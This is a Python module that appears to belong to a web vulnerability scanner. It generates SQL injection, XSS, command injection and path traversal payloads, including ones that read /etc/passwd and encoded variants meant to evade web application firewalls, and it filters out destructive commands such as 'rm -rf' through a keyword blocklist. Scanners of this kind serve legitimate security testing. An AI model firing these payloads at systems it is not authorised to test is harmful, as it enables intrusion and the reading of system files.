"""
PayloadGenerator — Pluggable payload synthesis engine (Phase 11).

Generates context-aware, dynamic payloads using a strategy-plugin
architecture.  Each vulnerability class has a registered PayloadStrategy
that encapsulates its generation logic.

Architecture:
  PayloadGenerator
    └── PayloadStrategyRegistry
          ├── SQLiPayloadStrategy
          ├── XSSPayloadStrategy
          ├── CmdInjectionPayloadStrategy
          ├── PathTraversalPayloadStrategy
          └── WAFBypassPayloadStrategy   (meta-strategy)

Falls back to the existing PayloadMutator for unregistered vuln classes.
"""

import logging
import random
import hashlib
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional

from core.payload_mutator import PayloadMutator

logger = logging.getLogger(__name__)


# ── Data Models ────────────────────────────────────────────────────────

@dataclass
class PayloadContext:
    """Context information for payload generation."""
    technology: str = ""
    param_type: str = "query"
    content_type: str = ""
    encoding: str = "utf-8"
    waf_detected: bool = False
    known_filters: List[str] = field(default_factory=list)
    db_type: str = ""
    os_type: str = ""


@dataclass
class GeneratedPayload:
    """A single generated payload with metadata."""
    payload: str
    vuln_class: str
    mutation_chain: List[str] = field(default_factory=list)
    expected_indicator: str = ""
    source: str = "template"
    strategy_name: str = ""
    strategy_version: str = ""


# ── Strategy Interface ─────────────────────────────────────────────────

class PayloadStrategy(ABC):
    """Abstract base class for pluggable payload strategies."""

    @property
    @abstractmethod
    def name(self) -> str:
        ...

    @property
    @abstractmethod
    def version(self) -> str:
        ...

    @abstractmethod
    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        ...

    @abstractmethod
    def supports_waf_evasion(self) -> bool:
        ...


# ── Registry ───────────────────────────────────────────────────────────

class PayloadStrategyRegistry:
    """Central registry for payload strategy plugins."""

    def __init__(self):
        self._strategies: Dict[str, PayloadStrategy] = {}

    def register(self, vuln_class: str, strategy: PayloadStrategy):
        self._strategies[vuln_class] = strategy
        logger.info("Registered payload strategy: %s → %s v%s", vuln_class, strategy.name, strategy.version)

    def unregister(self, vuln_class: str):
        if vuln_class in self._strategies:
            del self._strategies[vuln_class]

    def get(self, vuln_class: str) -> Optional[PayloadStrategy]:
        return self._strategies.get(vuln_class)

    def list_all(self) -> Dict[str, str]:
        return {k: f"{v.name} v{v.version}" for k, v in self._strategies.items()}


# ── Built-in Strategies ───────────────────────────────────────────────

class SQLiPayloadStrategy(PayloadStrategy):
    """SQL injection payloads with DB-specific variants."""

    name = "SQLi Payload Strategy"
    version = "1.0"

    _BASE = {
        "generic": [
            "' OR '1'='1",
            "' OR 1=1 --",
            "\" OR \"\"=\"",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "admin'--",
            "' OR ''='",
        ],
        "mysql": [
            "' UNION SELECT 1,@@version--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "' UNION SELECT NULL,table_name FROM information_schema.tables--",
        ],
        "postgres": [
            "' UNION SELECT NULL,version()--",
            "'; SELECT pg_sleep(5)--",
        ],
        "mssql": [
            "' UNION SELECT NULL,@@version--",
            "'; WAITFOR DELAY '0:0:5'--",
        ],
    }

    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        db = context.db_type.lower() if context.db_type else "generic"
        pool = list(self._BASE.get("generic", []))
        pool.extend(self._BASE.get(db, []))

        selected = random.sample(pool, min(count, len(pool)))
        results = []
        for p in selected:
            results.append(GeneratedPayload(
                payload=p,
                vuln_class="sqli",
                mutation_chain=["base"],
                expected_indicator="sql" if "UNION" in p else "timing",
                source="strategy",
                strategy_name=self.name,
                strategy_version=self.version,
            ))
        return results

    def supports_waf_evasion(self) -> bool:
        return True


class XSSPayloadStrategy(PayloadStrategy):
    """Cross-site scripting payloads with context-aware encoding."""

    name = "XSS Payload Strategy"
    version = "1.0"

    _PAYLOADS = [
        "<script>alert(1)</script>",
        "\"><script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>",
        "<body onload=alert(1)>",
        "'-alert(1)-'",
        "<details open ontoggle=alert(1)>",
    ]

    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        selected = random.sample(self._PAYLOADS, min(count, len(self._PAYLOADS)))
        results = []
        for p in selected:
            results.append(GeneratedPayload(
                payload=p,
                vuln_class="xss",
                mutation_chain=["base"],
                expected_indicator="alert(1)" if "alert" in p else "onerror",
                source="strategy",
                strategy_name=self.name,
                strategy_version=self.version,
            ))
        return results

    def supports_waf_evasion(self) -> bool:
        return True


class CmdInjectionPayloadStrategy(PayloadStrategy):
    """OS command injection payloads — Linux and Windows variants."""

    name = "Command Injection Strategy"
    version = "1.0"

    _PAYLOADS = {
        "linux": [
            "; ls -la",
            "&& ls -la",
            "| ls -la",
            "`ls -la`",
            "$(ls -la)",
            "; cat /etc/passwd",
            "| id",
        ],
        "windows": [
            "& dir",
            "| dir",
            "& whoami",
            "| type C:\\windows\\win.ini",
        ],
    }

    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        os_type = context.os_type.lower() if context.os_type else "linux"
        pool = list(self._PAYLOADS.get(os_type, self._PAYLOADS["linux"]))
        pool.extend(self._PAYLOADS.get("linux", []))  # always include linux

        selected = random.sample(pool, min(count, len(pool)))
        results = []
        for p in selected:
            results.append(GeneratedPayload(
                payload=p,
                vuln_class="cmd_injection",
                mutation_chain=["base"],
                expected_indicator="root:" if "/etc/passwd" in p else "uid=",
                source="strategy",
                strategy_name=self.name,
                strategy_version=self.version,
            ))
        return results

    def supports_waf_evasion(self) -> bool:
        return False


class PathTraversalPayloadStrategy(PayloadStrategy):
    """Path traversal payloads with encoding bypass variants."""

    name = "Path Traversal Strategy"
    version = "1.0"

    _PAYLOADS = [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "/etc/passwd",
        "....//....//....//etc/passwd",
        "..%252f..%252f..%252fetc/passwd",
        "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "..%00/etc/passwd",
        "..%c0%af..%c0%af..%c0%afetc/passwd",
    ]

    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        selected = random.sample(self._PAYLOADS, min(count, len(self._PAYLOADS)))
        results = []
        for p in selected:
            chain = ["base"]
            if "%25" in p:
                chain.append("double_url_encode")
            elif "%2e" in p or "%c0" in p:
                chain.append("url_encode")
            results.append(GeneratedPayload(
                payload=p,
                vuln_class="path_traversal",
                mutation_chain=chain,
                expected_indicator="root:" if "passwd" in p else "[extensions]",
                source="strategy",
                strategy_name=self.name,
                strategy_version=self.version,
            ))
        return results

    def supports_waf_evasion(self) -> bool:
        return True


class WAFBypassPayloadStrategy(PayloadStrategy):
    """
    Meta-strategy: wraps payloads from other strategies with
    WAF-evasion mutations (comment injection, case randomization,
    encoding chains).
    """

    name = "WAF Bypass Strategy"
    version = "1.0"

    def __init__(self):
        self._mutator = PayloadMutator()

    def generate(self, context: PayloadContext, count: int) -> List[GeneratedPayload]:
        # This strategy is meant to wrap existing payloads
        # When called directly, produce encoded SQLi variants
        base_payloads = [
            "' OR 1=1 --",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
        ]
        results = []
        for _ in range(min(count, len(base_payloads) * 3)):
            base = random.choice(base_payloads)
            mutated = self._mutator.mutate(base)
            results.append(GeneratedPayload(
                payload=mutated,
                vuln_class="waf_bypass",
                mutation_chain=["base", "waf_evasion"],
                expected_indicator="bypass",
                source="strategy",
                strategy_name=self.name,
                strategy_version=self.version,
            ))
        return results

    def supports_waf_evasion(self) -> bool:
        return True

    def wrap_payloads(self, payloads: List[GeneratedPayload]) -> List[GeneratedPayload]:
        """Apply WAF evasion mutations to an existing list of payloads."""
        wrapped = []
        for gp in payloads:
            mutated = self._mutator.mutate(gp.payload)
            wrapped.append(GeneratedPayload(
                payload=mutated,
                vuln_class=gp.vuln_class,
                mutation_chain=gp.mutation_chain + ["waf_evasion"],
                expected_indicator=gp.expected_indicator,
                source="strategy+waf",
                strategy_name=f"{gp.strategy_name}+WAF",
                strategy_version=gp.strategy_version,
            ))
        return wrapped


# ── Destructive Payload Blocklist ─────────────────────────────────────

_DESTRUCTIVE_KEYWORDS = [
    "DROP ", "DELETE ", "TRUNCATE ", "INTO OUTFILE",
    "INTO DUMPFILE", "ALTER ", "EXEC XP_", "SHUTDOWN",
    "rm -rf", "format c:", "del /f", "rmdir /s",
]


def _is_safe(payload: str) -> bool:
    upper = payload.upper()
    return not any(kw.upper() in upper for kw in _DESTRUCTIVE_KEYWORDS)


# ── PayloadGenerator ──────────────────────────────────────────────────

class PayloadGenerator:
    """
    Context-aware payload generation with pluggable strategy architecture.

    Dispatches to registered PayloadStrategy for the requested vuln_class.
    Falls back to PayloadMutator for unregistered classes.
    """

    def __init__(self, mutator: PayloadMutator = None, research_memory: Any = None):
        self._mutator = mutator or PayloadMutator()
        self._memory = research_memory
        self._registry = PayloadStrategyRegistry()
        self._waf_bypass = WAFBypassPayloadStrategy()

        # Register built-in strategies
        self._registry.register("sqli", SQLiPayloadStrategy())
        self._registry.register("xss", XSSPayloadStrategy())
        self._registry.register("cmd_injection", CmdInjectionPayloadStrategy())
        self._registry.register("path_traversal", PathTraversalPayloadStrategy())
        self._registry.register("waf_bypass", self._waf_bypass)

    def generate(
        self,
        hypothesis: Any,
        context: PayloadContext,
        count: int = 10,
    ) -> List[GeneratedPayload]:
        """
        Generate payloads for a hypothesis using the registered strategy.

        If WAF is detected and the strategy supports evasion,
        payloads are additionally wrapped with WAF bypass mutations.
        """
        vuln_class = getattr(hypothesis, "vuln_class", "generic")
        strategy = self._registry.get(vuln_class)

        if strategy:
            try:
                payloads = strategy.generate(context, count)
            except Exception as e:
                logger.warning("Strategy %s failed, falling back to mutator: %s", strategy.name, e)
                payloads = self._fallback_generate(vuln_class, count)
        else:
            payloads = self._fallback_generate(vuln_class, count)

        # WAF evasion wrapping
        if context.waf_detected:
            waf_strategy = self._registry.get(vuln_class)
            if waf_strategy and waf_strategy.supports_waf_evasion():
                payloads = self._waf_bypass.wrap_payloads(payloads)

        # Safety filter — remove destructive payloads
        payloads = [p for p in payloads if _is_safe(p.payload)]

        return payloads

    def register_strategy(self, vuln_class: str, strategy: PayloadStrategy):
        """Register a custom payload strategy at runtime."""
        self._registry.register(vuln_class, strategy)

    def unregister_strategy(self, vuln_class: str):
        self._registry.unregister(vuln_class)

    def list_strategies(self) -> Dict[str, str]:
        return self._registry.list_all()

    def _fallback_generate(self, vuln_class: str, count: int) -> List[GeneratedPayload]:
        """Fallback to PayloadMutator for unregistered vuln classes."""
        raw = self._mutator.get_payloads(vuln_class, count=count)
        return [
            GeneratedPayload(
                payload=p,
                vuln_class=vuln_class,
                mutation_chain=["mutator_fallback"],
                expected_indicator="",
                source="mutator_fallback",
                strategy_name="PayloadMutator",
                strategy_version="legacy",
            )
            for p in raw
        ]
